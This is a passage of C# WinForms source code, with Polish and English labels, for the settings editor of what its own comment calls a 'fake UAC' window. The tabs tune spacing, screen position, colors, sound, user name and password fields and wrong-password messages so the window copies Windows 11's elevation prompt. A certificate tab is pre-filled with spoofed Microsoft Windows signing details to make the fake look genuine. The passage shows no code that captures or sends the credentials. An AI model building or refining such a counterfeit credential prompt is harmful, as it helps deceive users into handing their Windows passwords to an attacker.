        info.Text = "Wybierz preset odstępów między tekstami w okienku UAC.\r\n"
                  + "Oryginalny UAC = obliczone z prawdziwych zrzutów.\r\n"
                  + "Customowy = wpisz własne wartości (w pikselach).";
        info.Location = new Point(10, y);
        info.Size = new Size(W, 54);
        info.Font = new Font("Segoe UI", 9);
        info.ForeColor = Color.FromArgb(80, 80, 80);
        content.Controls.Add(info);
        RegText(info,
            "Wybierz preset odstępów między tekstami w okienku UAC.\r\nOryginalny UAC = obliczone z prawdziwych zrzutów.\r\nCustomowy = wpisz własne wartości (w pikselach).",
            "Choose spacing preset between elements inside the UAC window.\r\nOriginal UAC = measured from real Win11 screenshots.\r\nCustom = enter your own values (in pixels).");
        y += 60;

        cmbSpacingPreset = AddCombo(content, "Preset odstępów:",
            new string[] {
                "Oryginalny UAC – długi (default)",
                "Oryginalny UAC – krótki",
                "Customowy (wpisuję sam poniżej)"
            }, 0, W, ref y,
            "Spacing preset:",
            new string[] {
                "Original UAC – tall (default)",
                "Original UAC – compact",
                "Custom (set manually below)"
            });

        y += 8;

        // Wszystkie pola custom w jednym panelu — ukryte dopóki użytkownik nie wybierze presetu "Customowy"
        pnlCustomSpacings = new Panel();
        pnlCustomSpacings.Location = new Point(0, y);
        pnlCustomSpacings.Size = new Size(W + 24, 400);
        pnlCustomSpacings.BackColor = Color.White;
        pnlCustomSpacings.Visible = false;   // domyślnie ukryte
        content.Controls.Add(pnlCustomSpacings);

        int cy = 0;  // y wewnątrz panelu
        Label lblCustom = new Label();
        lblCustom.Text = "Wartości customowe:";
        lblCustom.Location = new Point(10, cy);
        lblCustom.Size = new Size(W, 20);
        lblCustom.Font = new Font("Segoe UI", 9, FontStyle.Bold);
        pnlCustomSpacings.Controls.Add(lblCustom);
        RegText(lblCustom, "Wartości customowe:", "Custom values:");
        cy += 24;

        numSpcTopPad        = AddNum(pnlCustomSpacings, "Odstęp od szarego pasa do nazwy programu:",       18, W, ref cy, "Gap from top banner to program name:");
        numSpcAfterProgName = AddNum(pnlCustomSpacings, "Odstęp po nazwie programu (do linii 'Wydawca'):", 16, W, ref cy, "Gap after program name (to 'Publisher' line):");
        numSpcPubToOrigin   = AddNum(pnlCustomSpacings, "'Wydawca' → 'Pochodzenie pliku':",               20, W, ref cy, "'Publisher' → 'File origin':");
        numSpcOriginToLink  = AddNum(pnlCustomSpacings, "'Pochodzenie pliku' → 'Pokaż więcej szczegółów':", 46, W, ref cy, "'File origin' → 'Show more details':");
        numSpcLinkToPrompt  = AddNum(pnlCustomSpacings, "'Pokaż więcej szczegółów' → 'Aby kontynuować...':", 60, W, ref cy, "'Show more details' → 'To continue...':");
        numSpcPromptHeight  = AddNum(pnlCustomSpacings, "Wysokość bloku 'Aby kontynuować...' (2 linie):",    64, W, ref cy, "'To continue...' block height (2 lines):");
        numSpcLabelToField  = AddNum(pnlCustomSpacings, "Etykieta 'Nazwa użytkownika'/'Hasło' → pole:",     22, W, ref cy, "Label 'User name'/'Password' → input box:");
        numSpcFieldHeight   = AddNum(pnlCustomSpacings, "Wysokość pola + odstęp do następnej etykiety:",    48, W, ref cy, "Input box height + gap to next label:");
        numSpcPassToDomain  = AddNum(pnlCustomSpacings, "Pole hasła → linia 'Domena:':",                    50, W, ref cy, "Password box → 'Domain:' line:");
        pnlCustomSpacings.Size = new Size(W + 24, cy + 10);

        content.Height = y + 20;

        // Pokaż/ukryj panel na podstawie wybranego presetu (2 = Customowy)
        cmbSpacingPreset.SelectedIndexChanged += delegate(object s, EventArgs ev)
        {
            try
            {
                bool showCustom = (cmbSpacingPreset.SelectedIndex == 2);
                pnlCustomSpacings.Visible = showCustom;
                content.Height = showCustom ? (pnlCustomSpacings.Bottom + 10) : (y + 20);
            } catch { }
        };
    }

    // Pomocnik — NumericUpDown z etykietą
    static NumericUpDown AddNum(Control parent, string label, int defaultValue, int W, ref int y, string enLabel = null)
    {
        Label l = new Label();
        l.Text = label;
        l.Location = new Point(10, y);
        l.AutoSize = true;
        l.MaximumSize = new Size(W, 0);
        l.Font = new Font("Segoe UI", 9);
        parent.Controls.Add(l);
        if (enLabel != null) RegText(l, label, enLabel);
        y += Math.Max(18, l.PreferredHeight) + 2;

        NumericUpDown n = new NumericUpDown();
        n.Minimum = 0;
        n.Maximum = 200;
        n.Value = defaultValue;
        n.Location = new Point(10, y);
        n.Size = new Size(120, 24);
        n.Font = new Font("Segoe UI", 10);
        parent.Controls.Add(WrapBordered(n, new Padding(4, 2, 2, 2)));
        y += 30;
        return n;
    }

    // ─── Budowanie zakładki POŁOŻENIE ────────────────────────────────────
    //  Położenie okna fake UAC na ekranie oraz wskaźnika języka.
    //  Default: okno nieco niżej od środka (jak prawdziwy UAC), POL w rogu.
    //  Opcje:
    //    - "Ręcznie ustaw pozycję okna" (checkbox): odblokowuje pola X/Y + wysokość
    //    - "Pozycja wskaźnika języka" (dropdown): default / oryginal / custom
    static void BuildLocationTab(TabPage tab)
    {
        Panel scroll = new Panel();
        scroll.Dock = DockStyle.Fill;
        scroll.AutoScroll = true;
        scroll.BackColor = Color.White;
        tab.Controls.Add(scroll);

        int W = 560;
        Panel content = new Panel();
        content.Location = new Point(0, 0);
        content.Width = W + 24;
        content.BackColor = Color.White;
        scroll.Controls.Add(content);

        int y = 10;

        Label info = new Label();
        info.Text = "Położenie okna i wskaźnika języka — wartości w PROCENTACH rozdzielczości ekranu.\r\n"
                  + "Dzięki temu okno wygląda tak samo na FHD, 2K, 4K i na starszych ekranach.\r\n"
                  + "Domyślnie okno jest ~7% poniżej środka, wskaźnik w prawym dolnym rogu.";
        info.Location = new Point(10, y);
        info.Size = new Size(W, 60);
        info.Font = new Font("Segoe UI", 9);
        info.ForeColor = Color.FromArgb(80, 80, 80);
        content.Controls.Add(info);
        RegText(info,
            "Położenie okna i wskaźnika języka — wartości w PROCENTACH rozdzielczości ekranu.\r\nDzięki temu okno wygląda tak samo na FHD, 2K, 4K i na starszych ekranach.\r\nDomyślnie okno jest ~7% poniżej środka, wskaźnik w prawym dolnym rogu.",
            "Window and language indicator position — in PERCENTAGES of screen resolution.\r\nThis keeps the window consistent across FHD, 2K, 4K, and older displays.\r\nDefault: window ~7% below center, indicator in the bottom-right corner.");
        y += 66;

        // ── Pozycja okna ──
        chkPosManual = AddCheck(content, "Ręcznie ustaw pozycję i wysokość okna (odznacz = domyślna)", false, W, ref y,
            "Manually set window position and height (unchecked = default)");

        pnlPosCustom = new Panel();
        pnlPosCustom.Location = new Point(0, y);
        pnlPosCustom.Size = new Size(W + 24, 180);
        pnlPosCustom.BackColor = Color.White;
        pnlPosCustom.Visible = false;
        content.Controls.Add(pnlPosCustom);

        int cy = 0;
        numDialogH = AddNumRange(pnlPosCustom, "Wysokość okna (px — dla referencyjnej rozdzielczości 1920×1080):", 680, 300, 2000, W, ref cy,
            "Window height (px — for 1920×1080 reference resolution):");
        numOffsetX = AddNumSignedRange(pnlPosCustom, "Przesunięcie POZIOME w % szerokości ekranu (- w lewo, + w prawo):", 0,  -50, 50, W, ref cy,
            "HORIZONTAL offset in % of screen width (- left, + right):");
        numOffsetY = AddNumSignedRange(pnlPosCustom, "Przesunięcie PIONOWE w % wysokości ekranu (- w górę, + w dół):",  7,  -50, 50, W, ref cy,
            "VERTICAL offset in % of screen height (- up, + down):");
        pnlPosCustom.Size = new Size(W + 24, cy + 6);

        // Panel poniżej sekcji ręcznej pozycji (bez pustej luki gdy checkbox odznaczony)
        Panel pnlAfterPos = new Panel();
        pnlAfterPos.Location = new Point(0, y + 6);
        pnlAfterPos.Width = W + 24;
        pnlAfterPos.BackColor = Color.White;
        content.Controls.Add(pnlAfterPos);

        int py = 0;
        // ── Pozycja wskaźnika języka ──
        cmbLangPos = AddCombo(pnlAfterPos, "Pozycja wskaźnika języka:",
            new string[] {
                "Prawy dolny róg",
                "Oryginalny UAC — dokładnie jak w Win11 (default)",
                "Customowy — podaj margines poniżej"
            }, 1, W, ref py,
            "Language indicator position:",
            new string[] {
                "Bottom-right corner",
                "Original UAC — exact Win11 placement (default)",
                "Custom — set margin below"
            });

        pnlLangCustom = new Panel();
        pnlLangCustom.Location = new Point(0, py);
        pnlLangCustom.Size = new Size(W + 24, 100);
        pnlLangCustom.BackColor = Color.White;
        pnlLangCustom.Visible = false;
        pnlAfterPos.Controls.Add(pnlLangCustom);

        int ly = 0;
        numLangX = AddNumRange(pnlLangCustom, "Odległość wskaźnika od PRAWEJ krawędzi (% szerokości ekranu):",  4, 1, 30, W, ref ly,
            "Indicator distance from RIGHT edge (% of screen width):");
        numLangY = AddNumRange(pnlLangCustom, "Odległość wskaźnika od DOLNEJ krawędzi (% wysokości ekranu):",   5, 1, 30, W, ref ly,
            "Indicator distance from BOTTOM edge (% of screen height):");
        pnlLangCustom.Size = new Size(W + 24, ly + 6);

        pnlAfterPos.Height = py + 10;
        content.Height = pnlAfterPos.Bottom + 10;

        chkPosManual.CheckedChanged += delegate(object s, EventArgs ev)
        {
            try
            {
                content.SuspendLayout();
                pnlPosCustom.Visible = chkPosManual.Checked;
                pnlAfterPos.Top = chkPosManual.Checked ? (pnlPosCustom.Bottom + 6) : (pnlPosCustom.Top + 6);
                content.Height = pnlAfterPos.Bottom + 10;
                content.ResumeLayout(true);
            } catch { }
        };

        cmbLangPos.SelectedIndexChanged += delegate(object s, EventArgs ev)
        {
            try
            {
                pnlLangCustom.Visible = (cmbLangPos.SelectedIndex == 2);
                pnlAfterPos.Height = pnlLangCustom.Visible ? (pnlLangCustom.Bottom + 6) : (py + 10);
                content.Height = pnlAfterPos.Bottom + 10;
            } catch { }
        };
    }

    // Pomocnik — NumericUpDown z własnym zakresem (dla wartości spoza 0–200)
    static NumericUpDown AddNumRange(Control parent, string label, int defaultValue, int min, int max, int W, ref int y, string enLabel = null)
    {
        Label l = new Label();
        l.Text = label;
        l.Location = new Point(10, y);
        l.AutoSize = true;
        l.MaximumSize = new Size(W, 0);
        l.Font = new Font("Segoe UI", 9);
        parent.Controls.Add(l);
        if (enLabel != null) RegText(l, label, enLabel);
        y += Math.Max(18, l.PreferredHeight) + 2;

        NumericUpDown n = new NumericUpDown();
        n.Minimum = min;
        n.Maximum = max;
        n.Value = defaultValue;
        n.Location = new Point(10, y);
        n.Size = new Size(120, 24);
        n.Font = new Font("Segoe UI", 10);
        parent.Controls.Add(WrapBordered(n, new Padding(4, 2, 2, 2)));
        y += 30;
        return n;
    }

    // Pomocnik — NumericUpDown ze znakiem i własnym zakresem
    static NumericUpDown AddNumSignedRange(Control parent, string label, int defaultValue, int min, int max, int W, ref int y, string enLabel = null)
    {
        Label l = new Label();
        l.Text = label;
        l.Location = new Point(10, y);
        l.AutoSize = true;
        l.MaximumSize = new Size(W, 0);
        l.Font = new Font("Segoe UI", 9);
        parent.Controls.Add(l);
        if (enLabel != null) RegText(l, label, enLabel);
        y += Math.Max(18, l.PreferredHeight) + 2;

        NumericUpDown n = new NumericUpDown();
        n.Minimum = min;
        n.Maximum = max;
        n.Value = defaultValue;
        n.Location = new Point(10, y);
        n.Size = new Size(120, 24);
        n.Font = new Font("Segoe UI", 10);
        parent.Controls.Add(WrapBordered(n, new Padding(4, 2, 2, 2)));
        y += 30;
        return n;
    }

    // Pomocnik — NumericUpDown przyjmujący wartości ujemne (stary zakres -1000..1000)
    static NumericUpDown AddNumSigned(Control parent, string label, int defaultValue, int W, ref int y)
    {
        Label l = new Label();
        l.Text = label;
        l.Location = new Point(10, y);
        l.AutoSize = true;
        l.MaximumSize = new Size(W, 0);
        l.Font = new Font("Segoe UI", 9);
        parent.Controls.Add(l);
        y += Math.Max(18, l.PreferredHeight) + 2;

        NumericUpDown n = new NumericUpDown();
        n.Minimum = -1000;
        n.Maximum = 1000;
        n.Value = defaultValue;
        n.Location = new Point(10, y);
        n.Size = new Size(120, 24);
        n.Font = new Font("Segoe UI", 10);
        parent.Controls.Add(WrapBordered(n, new Padding(4, 2, 2, 2)));
        y += 30;
        return n;
    }

    static List<string[]> CreateDefaultCertRows()
    {
        string rsaDetail =
            "30 82 01 0a 02 82 01 01 00 a1 e4 dd 1a 76\r\n" +
            "29 53 19 ad 68 06 3f dc b6 52 f8 19 e5 6f\r\n" +
            "d6 4d 24 31 31 e8 a7 9b d9 68 be 0a 5c 84\r\n" +
            "ef dd b0 40 8f 55 94 b3 7e 56 14 df 81 b0\r\n" +
            "2b 0e 8d 99 72 49 38 8f b5 02 4f ca 59 73\r\n" +
            "a7 d6 9c 9d 29 82 02 a8 c7 d2 a0 85 e1 8e\r\n" +
            "12 92 7c 15 d1 53 c4 a1 0e 84 31 5b da 33\r\n" +
            "a3 86 2e 2b bf e9 3b 14 8b a1 15 24 e8 b2\r\n" +
            "6f a7 c9 0f 05 4e 7f 65 e0 46 c9 3e 06 94";

        return new List<string[]>(new string[][] {
            new string[] { "v1", "0", "Wersja", "V3", "V3" },
            new string[] { "v1", "0", "Numer seryjny", "330000059b7abc51a19e7124ab00010000059b", "330000059b7abc51a19e7124ab00010000059b" },
            new string[] { "v1", "0", "Algorytm podpisu", "sha256RSA", "sha256RSA" },
            new string[] { "v1", "0", "Algorytm wyznaczania wartości skrótu podpisu", "sha256", "sha256" },
            new string[] { "v1", "0", "Wystawca", "Microsoft Windows Production PCA 2011", "CN = Microsoft Windows Production PCA 2011\r\nO = Microsoft Corporation\r\nL = Redmond\r\nS = Washington\r\nC = US" },
            new string[] { "v1", "0", "Ważny od", "Thursday, April 16, 2026 8:09:12 AM", "Thursday, April 16, 2026 8:09:12 AM" },
            new string[] { "v1", "0", "Ważny do", "Saturday, October 17, 2026 8:09:12 AM", "Saturday, October 17, 2026 8:09:12 AM" },
            new string[] { "v1", "0", "Podmiot", "Microsoft Windows", "CN = Microsoft Windows\r\nO = Microsoft Corporation\r\nL = Redmond\r\nS = Washington\r\nC = US" },
            new string[] { "v1", "0", "Klucz publiczny", "RSA (2048 Bits)", rsaDetail },
            new string[] { "v1", "0", "Parametry klucza publicznego", "05 00", "05 00" },
            new string[] { "ext", "1", "Ulepszone użycie klucza", "Weryfikacja składników systemu Windows (1.3.6.1.4.1.311.10.3.6)", "Weryfikacja składników systemu Windows (1.3.6.1.4.1.311.10.3.6)" },
            new string[] { "ext", "1", "Identyfikator klucza podmiotu", "1343bfb4ee0ec62e549e9bad3112cb8043ca2e9d", "1343bfb4ee0ec62e549e9bad3112cb8043ca2e9d" },
            new string[] { "ext", "1", "Alternatywna nazwa podmiotu", "Adres katalogu:SERIALNUMBER=230865+505298", "Adres katalogu:\r\nSERIALNUMBER=230865+505298" },
            new string[] { "ext", "1", "Identyfikator klucza urzędu", "Identyfikator klucza=a92902398e16c49778cd90f99e4f9ae17c95af19", "Identyfikator klucza=a92902398e16c49778cd90f99e4f9ae17c95af19" },
            new string[] { "ext", "1", "Punkty dystrybucji listy CRL", "[1]Punkt dystrybucji listy CRL: Nazwa punktu dystrybucji: http://www.microsoft.com/pkiops/crl/MicWinProPCA2011_2011-10-19.crl", "[1]Punkt dystrybucji listy CRL\r\n     Nazwa punktu dystrybucji:\r\n          Pełna nazwa:\r\n               URL=http://www.microsoft.com/pkiops/crl/MicWinProPCA2011_2011-10-19.crl" },
            new string[] { "ext", "1", "Dostęp do informacji o urzędzie", "[1]Dostęp do informacji o urzędzie: Metoda dostępu=Urząd certyfikacji - wystawca (1.3.6.1.5.5.7.48.2)", "[1]Dostęp do informacji o urzędzie\r\n     Metoda dostępu=Urząd certyfikacji - wystawca (1.3.6.1.5.5.7.48.2)\r\n     Nazwa zapasowa:\r\n          Adres\r\nURL=http://www.microsoft.com/pkiops/certs/MicWinProPCA2011_2011-10-19.crt" },
            new string[] { "ext", "2", "Podstawowe warunki ograniczeń", "Typ podmiotu=Jednostka końcowa, Warunki ograniczające długości ścieżki=Brak", "Typ podmiotu=Jednostka końcowa\r\nWarunki ograniczające długości ścieżki=Brak" },
            new string[] { "prop", "3", "Odcisk palca", "dc91e564d5bc1e3a8e02d6a8711c48927518229d", "dc91e564d5bc1e3a8e02d6a8711c48927518229d" },
            new string[] { "prop", "3", "Rozszerzone informacje o błędach", "Stan odwołania: OK", "Stan odwołania: OK" }
        });
    }

    // ─── Budowanie zakładki TEKSTY / WYGLĄD ──────────────────────────────────
    static void BuildTextsAndLookTab(TabPage tab)
    {
        Panel scroll = new Panel();
        scroll.Dock = DockStyle.Fill;
        scroll.AutoScroll = true;
        scroll.BackColor = Color.White;
        tab.Controls.Add(scroll);

        int W = 560;
        Panel content = new Panel();
        content.Location = new Point(0, 0);
        content.Width = W + 24;
        content.BackColor = Color.White;
        scroll.Controls.Add(content);

        int y = 12;

        Label info = new Label();
        info.Text = "Opcjonalne nadpisanie tekstów, wymiarów, przyciemnienia tła, koloru akcentu i dźwięku UAC.\r\n"
                  + "Puste pola oznaczają oryginalne wartości Windows 11.";
        info.Location = new Point(10, y);
        info.Size = new Size(W, 36);
        info.Font = new Font("Segoe UI", 8.5f);
        info.ForeColor = Color.FromArgb(95, 95, 95);
        content.Controls.Add(info);
        RegText(info,
            "Opcjonalne nadpisanie tekstów, wymiarów, przyciemnienia tła, koloru akcentu i dźwięku UAC.\r\nPuste pola oznaczają oryginalne wartości Windows 11.",
            "Optional overrides for texts, dimensions, overlay dimming, accent color, and UAC sound.\r\nEmpty fields keep original Windows 11 defaults.");
        y += 42;

        txtCustomQuestion = AddTextField(content, "Własne pytanie główne (puste = oryginalne):", "", W, ref y,
            "Custom main question (empty = default):");
        txtCustomYesLabel = AddTextField(content, "Własny napis przycisku 'Tak' (puste = domyślny):", "", W, ref y,
            "Custom 'Yes' button text (empty = default):");
        txtCustomNoLabel = AddTextField(content, "Własny napis przycisku 'Nie' (puste = domyślny):", "", W, ref y,
            "Custom 'No' button text (empty = default):");
        txtCustomErrorMsg = AddTextField(content, "Własny komunikat błędnego hasła (puste = domyślny):", "", W, ref y,
            "Custom wrong-password error message (empty = default):");
        txtCustomDetailsLink = AddTextField(content, "Własny tekst linku 'Pokaż więcej szczegółów' (puste = domyślny):", "", W, ref y,
            "Custom 'Show more details' link text (empty = default):");

        y += 6;
        numDialogWidth = AddNumRange(content, "Szerokość okna UAC (px — domyślnie 460):", 460, 320, 820, W, ref y,
            "UAC dialog width (px — default 460):");

        chkCustomOverlayAlpha = AddCheck(content, "Własne przyciemnienie tła za oknem UAC (0 = brak, 255 = pełna czerń)", false, W, ref y,
            "Custom background overlay dimming (0 = none, 255 = solid black)");
        numOverlayAlpha = AddNumRange(content, "Siła przyciemnienia tła (0-255, domyślnie 150):", 150, 0, 255, W, ref y,
            "Background dim opacity (0-255, default 150):");
        numOverlayAlpha.Enabled = false;
        chkCustomOverlayAlpha.CheckedChanged += delegate(object s, EventArgs ev)
        {
            try { numOverlayAlpha.Enabled = chkCustomOverlayAlpha.Checked; } catch { }
        };

        txtCustomAccentHex = AddTextField(content, "Własny kolor akcentu — przycisk 'Nie' i linki (HEX, np. #0067C0; puste = domyślny):", "", W, ref y,
            "Custom accent color — 'No' button & links (HEX, e.g. #0067C0; empty = default):");

        y += 4;
        Label lblColorsHdr = new Label();
        lblColorsHdr.Text = "Dokładne kolory poszczególnych elementów (HEX, np. #141414 — puste = domyślne z motywu):";
        lblColorsHdr.Location = new Point(10, y);
        lblColorsHdr.Size = new Size(W, 20);
        lblColorsHdr.Font = new Font("Segoe UI", 9, FontStyle.Bold);
        lblColorsHdr.ForeColor = Color.FromArgb(0, 103, 192);
        lblColorsHdr.Tag = "accent";
        content.Controls.Add(lblColorsHdr);
        RegText(lblColorsHdr,
            "Dokładne kolory poszczególnych elementów (HEX, np. #141414 — puste = domyślne z motywu):",
            "Exact per-element colors (HEX, e.g. #141414 — empty = theme default):");
        y += 24;

        customColorSlots.Clear();
        string[,] colorDefs = new string[,] {
            { "CUSTOM_TOP_HEX",         "CLR_TOP",         "Górny pasek (nagłówek UAC):",               "Top header bar:" },
            { "CUSTOM_BODY_HEX",        "CLR_BODY",        "Tło głównego okna (korpus):",               "Main dialog body background:" },
            { "CUSTOM_BAR_HEX",         "CLR_BAR",         "Dolny pasek (tło za Tak / Nie):",           "Bottom button bar background:" },
            { "CUSTOM_TEXT_HEX",        "CLR_TEXT",        "Główny tekst i etykiety:",                  "Main text & labels:" },
            { "CUSTOM_LINK_HEX",        "CLR_LINK",        "Linki (szczegóły / więcej opcji):",         "Links (details / more options):" },
            { "CUSTOM_YES_BG_HEX",      "CLR_YES_BG",      "Przycisk 'Tak' — tło:",                     "'Yes' button — background:" },
            { "CUSTOM_YES_BRD_HEX",     "CLR_YES_BRD",     "Przycisk 'Tak' — obramowanie:",             "'Yes' button — border:" },
            { "CUSTOM_YES_TEXT_HEX",    "CLR_YES_TEXT",    "Przycisk 'Tak' — tekst:",                   "'Yes' button — text:" },
            { "CUSTOM_NO_BG_HEX",       "CLR_NO_BG",       "Przycisk 'Nie' — tło:",                     "'No' button — background:" },
            { "CUSTOM_NO_TEXT_HEX",     "CLR_NO_TEXT",     "Przycisk 'Nie' — tekst:",                   "'No' button — text:" },
            { "CUSTOM_FIELD_BG_HEX",    "CLR_FLD_BG",      "Pola Login / Hasło — tło:",                 "Input boxes — background:" },
            { "CUSTOM_FIELD_BRD_HEX",   "CLR_FLD_BRD",     "Pola Login / Hasło — ramka:",               "Input boxes — border:" },
            { "CUSTOM_FIELD_FOCUS_HEX", "CLR_FLD_FOCUS",   "Pola Login / Hasło — ramka focus:",         "Input boxes — focus border:" },
            { "CUSTOM_FIELD_TEXT_HEX",  "CLR_FLD_TEXT",    "Pola Login / Hasło — kolor tekstu:",        "Input boxes — text color:" },
            { "CUSTOM_ERROR_HEX",       "CLR_ERROR",       "Komunikat błędnego hasła:",                 "Wrong password error text:" },
            { "CUSTOM_BORDER_HEX",      "CLR_BORDER",      "Krawędź okna / linia podziału:",            "Dialog edge / divider line:" }
        };

        for (int ci = 0; ci < colorDefs.GetLength(0); ci++)
        {
            string cVar = colorDefs[ci, 0];
            string pKey = colorDefs[ci, 1];
            string plT  = colorDefs[ci, 2];
            string enT  = colorDefs[ci, 3];

            Label lblC = new Label();
            lblC.Text = plT;
            lblC.Location = new Point(12, y + 3);
            lblC.Size = new Size(270, 20);
            lblC.Font = new Font("Segoe UI", 8.8f);
            content.Controls.Add(lblC);
            RegText(lblC, plT, enT);

            TextBox tbC = new TextBox();
            tbC.Text = "";
            tbC.Location = new Point(286, y);
            tbC.Size = new Size(125, 22);
            tbC.Font = new Font("Consolas", 9f);
            content.Controls.Add(tbC);

            Panel swatch = new Panel();
            swatch.Location = new Point(417, y + 1);
            swatch.Size = new Size(24, 20);
            swatch.BorderStyle = BorderStyle.FixedSingle;
            swatch.BackColor = Color.Transparent;
            content.Controls.Add(swatch);

            tbC.TextChanged += delegate(object s, EventArgs ev)
            {
                try
                {
                    string h = tbC.Text.Trim();
                    if (string.IsNullOrEmpty(h)) { swatch.BackColor = Color.Transparent; return; }
                    if (!h.StartsWith("#")) h = "#" + h;
                    swatch.BackColor = ColorTranslator.FromHtml(h);
                }
                catch { swatch.BackColor = Color.Transparent; }
            };

            Button btnPick = new Button();
            btnPick.Text = "Wybierz...";
            btnPick.Location = new Point(447, y - 1);
            btnPick.Size = new Size(85, 24);
            btnPick.Font = new Font("Segoe UI", 8.2f);
            btnPick.Cursor = Cursors.Hand;
            btnPick.Click += delegate(object s, EventArgs ev)
            {
                try
                {
                    using (ColorDialog cd = new ColorDialog())
                    {
                        cd.FullOpen = true;
                        try
                        {
                            string cur = tbC.Text.Trim();
                            if (!string.IsNullOrEmpty(cur))
                            {
                                if (!cur.StartsWith("#")) cur = "#" + cur;
                                cd.Color = ColorTranslator.FromHtml(cur);
                            }
                        } catch { }
                        if (cd.ShowDialog() == DialogResult.OK)
                            tbC.Text = string.Format("#{0:X2}{1:X2}{2:X2}", cd.Color.R, cd.Color.G, cd.Color.B);
                    }
                } catch { }
            };
            RegText(btnPick, "Wybierz...", "Pick...");
            content.Controls.Add(btnPick);

            Button btnClrOne = new Button();
            btnClrOne.Text = "X";
            btnClrOne.Location = new Point(536, y - 1);
            btnClrOne.Size = new Size(26, 24);
            btnClrOne.Font = new Font("Segoe UI", 8f);
            btnClrOne.Cursor = Cursors.Hand;
            btnClrOne.Click += delegate(object s, EventArgs ev) { tbC.Text = ""; };
            content.Controls.Add(btnClrOne);

            customColorSlots.Add(new ColorSlot { CodeVar = cVar, ProfKey = pKey, Box = tbC });
            y += 28;
        }

        Button btnClearAllColors = new Button();
        btnClearAllColors.Text = "Wyczyść wszystkie własne kolory (wróć do motywu)";
        btnClearAllColors.Location = new Point(12, y + 2);
        btnClearAllColors.Size = new Size(340, 26);
        btnClearAllColors.Font = new Font("Segoe UI", 8.5f);
        btnClearAllColors.Cursor = Cursors.Hand;
        btnClearAllColors.Click += delegate(object s, EventArgs ev)
        {
            if (txtCustomAccentHex != null) txtCustomAccentHex.Text = "";
            foreach (ColorSlot cs in customColorSlots)
                if (cs.Box != null) cs.Box.Text = "";
        };
        RegText(btnClearAllColors, "Wyczyść wszystkie własne kolory (wróć do motywu)", "Clear all custom colors (reset to theme)");
        content.Controls.Add(btnClearAllColors);
        y += 34;

        y += 6;
        cmbUacSoundMode = AddCombo(content, "Dźwięk przy otwarciu okna UAC:",
            new string[] {
                "Domyślny dźwięk UAC (wbudowany uac.wav)",
                "Własny plik dźwiękowy (.wav)",
                "Brak dźwięku (wyciszony)"
            }, 0, W, ref y,
            "Sound when UAC window opens:",
            new string[] {
                "Default UAC sound (built-in uac.wav)",
                "Custom sound file (.wav)",
                "No sound (muted)"
            });

        pnlCustomWav = new Panel();
        pnlCustomWav.Location = new Point(0, y);
        pnlCustomWav.Size = new Size(W + 24, 62);
        pnlCustomWav.BackColor = Color.White;
        pnlCustomWav.Visible = false;
        content.Controls.Add(pnlCustomWav);

        int wy = 0;
        txtCustomWavPath = AddFilePicker(pnlCustomWav, "Własny plik .wav:", "Audio WAV|*.wav|Wszystkie pliki|*.*", W, ref wy,
            "Custom .wav file:");
        pnlCustomWav.Size = new Size(W + 24, wy + 6);

        cmbUacSoundMode.SelectedIndexChanged += delegate(object s, EventArgs ev)
        {
            try
            {
                bool showWav = (cmbUacSoundMode.SelectedIndex == 1);
                pnlCustomWav.Visible = showWav;
                content.Height = (showWav ? pnlCustomWav.Bottom : pnlCustomWav.Top) + 16;
            } catch { }
        };

        content.Height = pnlCustomWav.Top + 16;
    }

    // ─── Budowanie zakładki CERTYFIKAT ────────────────────────────────────────
    static void BuildCertTab(TabPage tab)
    {
        Panel scroll = new Panel();
        scroll.Dock = DockStyle.Fill;
        scroll.AutoScroll = true;
        scroll.BackColor = Color.White;
        tab.Controls.Add(scroll);

        int W = 560;
        Panel content = new Panel();
        content.Location = new Point(0, 0);
        content.Width = W + 24;
        content.BackColor = Color.White;
        scroll.Controls.Add(content);

        int y = 12;

        Label info = new Label();
        info.Text = "Konfiguracja okna certyfikatu ('Pokaż informacje o certyfikacie wydawcy').\r\n"
                  + "Domyślnie wypełnione jak w oryginalnym Windows PowerShell — możesz zmienić dowolny wpis.";
        info.Location = new Point(10, y);
        info.Size = new Size(W, 38);
        info.Font = new Font("Segoe UI", 9);
        info.ForeColor = Color.FromArgb(80, 80, 80);
        content.Controls.Add(info);
        RegText(info,
            "Konfiguracja okna certyfikatu ('Pokaż informacje o certyfikacie wydawcy').\r\nDomyślnie wypełnione jak w oryginalnym Windows PowerShell — możesz zmienić dowolny wpis.",
            "Publisher certificate dialog settings ('Show information about the publisher's certificate').\r\nPre-filled like original Windows PowerShell — you can edit any entry.");
        y += 42;

        chkShowCertLink = AddCheck(content, "Pokazuj link 'Pokaż informacje o certyfikacie wydawcy' (gdy wydawca zweryfikowany)", true, W, ref y,
            "Show 'Show publisher certificate information' link (when publisher verified)");
        y += 4;

        pnlCertBody = new Panel();
        pnlCertBody.Location = new Point(0, y);
        pnlCertBody.Width = W + 24;
        pnlCertBody.BackColor = Color.White;
        content.Controls.Add(pnlCertBody);

        int by = 4;

        // ── SEKCJA 1: OGÓLNE & ŚCIEŻKA CERTYFIKACJI ──
        Label lblSec1 = new Label();
        lblSec1.Text = "KARTA 'OGÓLNE' I 'ŚCIEŻKA CERTYFIKACJI'";
        lblSec1.Location = new Point(10, by);
        lblSec1.AutoSize = true;
        lblSec1.Font = new Font("Segoe UI", 9.5f, FontStyle.Bold);
        lblSec1.ForeColor = Color.FromArgb(0, 103, 192);
        lblSec1.Tag = "accent";
        pnlCertBody.Controls.Add(lblSec1);
        RegText(lblSec1, "KARTA 'OGÓLNE' I 'ŚCIEŻKA CERTYFIKACJI'", "'GENERAL' AND 'CERTIFICATION PATH' TABS");
        by += 24;

        txtCertIssuedTo = AddTextField(pnlCertBody, "Wystawiony dla:", "Microsoft Windows", W, ref by, "Issued to:");
        txtCertIssuedBy = AddTextField(pnlCertBody, "Wystawiony przez:", "Microsoft Windows Production PCA 2011", W, ref by, "Issued by:");

        // Ważny od / Ważny do w jednym wierszu (2 kolumny)
        int halfW = (W - 14) / 2;
        Label lblVf = new Label();
        lblVf.Text = "Ważny od (zakładka Ogólne):";
        lblVf.Location = new Point(10, by);
        lblVf.Size = new Size(halfW, 18);
        lblVf.Font = new Font("Segoe UI", 9);
        pnlCertBody.Controls.Add(lblVf);
        RegText(lblVf, "Ważny od (zakładka Ogólne):", "Valid from (General tab):");

        Label lblVt = new Label();
        lblVt.Text = "Ważny do (zakładka Ogólne):";
        lblVt.Location = new Point(10 + halfW + 14, by);
        lblVt.Size = new Size(halfW, 18);
        lblVt.Font = new Font("Segoe UI", 9);
        pnlCertBody.Controls.Add(lblVt);
        RegText(lblVt, "Ważny do (zakładka Ogólne):", "Valid to (General tab):");
        by += 20;

        txtCertValidFrom = new TextBox();
